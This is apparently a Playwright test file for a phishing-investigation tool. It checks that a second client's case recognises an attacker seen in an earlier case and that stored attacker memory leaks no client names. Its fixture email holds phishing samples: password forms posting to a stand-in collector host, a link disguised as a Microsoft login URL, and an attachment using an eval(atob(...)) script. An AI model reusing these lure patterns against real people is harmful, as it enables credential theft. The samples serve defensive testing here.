import { expect, test, type Page } from '@playwright/test'

/**
 * Two clients phished with the same kit: the second case recognises the first by its domain and its
 * attachment, from the browser store and from the server's, and what is offered for a report names
 * neither the first client nor its case.
 */
const mail = (client: string, person: string, link: string) =>
  [
    `From: Billing <billing@partner-${client}.example>`,
    `To: ${person} <${person.toLowerCase()}@${client}.example>`,
    `Date: Mon, ${client === 'acme-corp' ? 7 : 21} Sep 2026 10:00:00 +0000`,
    `Subject: Invoice for ${person}`,
    'MIME-Version: 1.0',
    'Content-Type: multipart/mixed; boundary=b1',
    '',
    '--b1',
    'Content-Type: text/html; charset=utf-8',
    '',
    `<html><form action="${link}"><input type="password" name="password"><button>Open invoice</button></form><a href="${link}">https://www.microsoft.com/login</a></html>`,
    '--b1',
    'Content-Type: text/html; name="invoice.html"',
    'Content-Disposition: attachment; filename="invoice.html"',
    '',
    '<html><script>eval(atob("ZG9jdW1lbnQ="))</script><form action="https://collector-kit.example/p"><input type="password"></form></html>',
    '--b1--',
    '',
  ].join('\r\n')

async function phishedCase(page: Page, name: string, storage: 'browser' | 'server', client: string, person: string, link: string) {
  await page.getByRole('button', { name: '+ case' }).click()
  await page.getByRole('dialog').getByRole('textbox').first().fill(name)
  await page.getByRole('radio', { name: storage === 'browser' ? /Browser/ : /Server/ }).check()
  await page.getByRole('button', { name: 'create', exact: false }).last().click()
  await expect(page.locator('main').getByText(`${storage} store`)).toBeVisible()
  await expect(page.getByText('no evidence yet')).toBeVisible()
  await page
    .locator('input[type=file]')
    .first()
    .setInputFiles({ name: 'lure.eml', mimeType: 'message/rfc822', buffer: Buffer.from(mail(client, person, link)) })
  await expect(page.locator('tr').filter({ hasText: 'lure.eml' })).toContainText('done', { timeout: 90_000 })
  await page.getByText('Review', { exact: true }).first().click()
  const confirm = page.getByRole('button', { name: /^confirmed\b/ }).first()
  await expect(confirm).toBeVisible({ timeout: 15_000 })
  await confirm.click()
  await page.getByText('Investigation', { exact: true }).first().click()
  await page
    .getByRole('button', { name: /Earlier cases/ })
    .first()
    .click()
}

for (const storage of ['browser', 'server'] as const)
  test(`a second client's case recognises the attacker of the first (${storage} store)`, async ({ page }, testInfo) => {
    await page.goto('/')
    await page.getByRole('button', { name: /^Open case/ }).click()
    await phishedCase(page, 'Acme Corp', storage, 'acme-corp', 'Dupont', 'https://login.collector-kit.example/a')
    await expect(page.getByText('No earlier case is remembered')).toBeVisible({ timeout: 30_000 })
    await expect(page.getByRole('checkbox', { name: 'remember domain collector-kit.example' })).toBeChecked()
    // the sender is not ticked for the analyst: here it names the client, and is not offered at all
    await expect(page.getByRole('checkbox', { name: /partner/ })).toHaveCount(0)
    await page.getByRole('button', { name: /^Remember \d+ trace/ }).click()
    await expect(page.getByRole('heading', { name: 'This attacker will be recognised' })).toBeVisible()

    await phishedCase(page, 'Borealis', storage, 'borealis', 'Martin', 'https://portal.collector-kit.example/b')
    const match = page.getByRole('region', { name: 'Match with Acme Corp' })
    await expect(match).toContainText('strong link', { timeout: 30_000 })
    await expect(match).toContainText('collector-kit.example')
    await page.setViewportSize({ width: 1440, height: 1100 })
    await page.screenshot({ path: testInfo.outputPath('match.png') })
    await page.getByRole('button', { name: 'Same attacker' }).click()
    await expect(match.getByRole('button', { name: 'Same attacker' })).toHaveAttribute('aria-pressed', 'true')
    // nothing of the first client is in what the browser keeps of its attacker
    const kept = await page.evaluate(
      () =>
        new Promise<string>((resolve, reject) => {
          const open = indexedDB.open('remn')
          open.onerror = () => reject(open.error)
          open.onsuccess = () => {
            const all = open.result.transaction('kv').objectStore('kv').getAll(IDBKeyRange.bound('attacker-memory:', 'attacker-memory:~'))
            all.onsuccess = () => resolve(JSON.stringify(all.result))
          }
        }),
    )
    expect(kept).toContain('collector-kit.example')
    expect(kept).not.toMatch(/acme|dupont|lure|invoice/i)
  })
